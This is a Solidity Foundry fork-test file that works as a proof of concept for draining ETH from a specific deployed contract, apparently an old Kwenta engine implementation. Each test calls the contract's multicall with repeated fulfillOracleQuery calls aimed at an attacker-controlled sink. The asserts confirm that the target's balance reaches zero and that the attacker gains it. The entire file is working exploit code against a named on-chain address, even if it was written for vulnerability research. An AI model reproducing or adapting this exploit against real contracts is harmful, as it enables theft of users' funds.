// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {KwentaDrainSink, IOldEngine} from "../src/KwentaDrain.s.sol";

interface Vm {
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
}

contract KwentaDrainForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant OLD_IMPL = 0x7219cECaA0923dDfE7cDB3b782Aff7a69A2Ae478;
    address constant ATTACKER = address(0x000000000000000000000000000000000000bEEF);
    event log_named_uint(string key, uint256 val);

    function _run(uint256 k, uint256 v) internal {
        require(OLD_IMPL.balance == 0.01 ether, "bal");
        KwentaDrainSink sink = new KwentaDrainSink(payable(ATTACKER));
        vm.deal(ATTACKER, v);
        uint256 start = ATTACKER.balance;
        bytes[] memory calls = new bytes[](k);
        bytes memory cd = abi.encodeCall(IOldEngine.fulfillOracleQuery, (payable(address(sink)), bytes("")));
        for (uint256 i = 0; i < k; i++) calls[i] = cd;
        vm.prank(ATTACKER);
        (bool ok,) = OLD_IMPL.call{value: v}(abi.encodeCall(IOldEngine.multicall, (calls)));
        require(ok, "multicall failed");
        require(OLD_IMPL.balance == 0, "not drained");
        require(ATTACKER.balance == start + 0.01 ether, "net mismatch");
        emit log_named_uint("k", k);
        emit log_named_uint("v_wei", v);
        emit log_named_uint("net_gain_wei", ATTACKER.balance - start);
    }

    function test_drain_k2() public { _run(2, 0.01 ether); }
    function test_drain_k11() public { _run(11, 0.001 ether); }
    function test_drain_k51() public { _run(51, 0.0002 ether); }
    function test_drain_k101() public { _run(101, 0.0001 ether); }
}
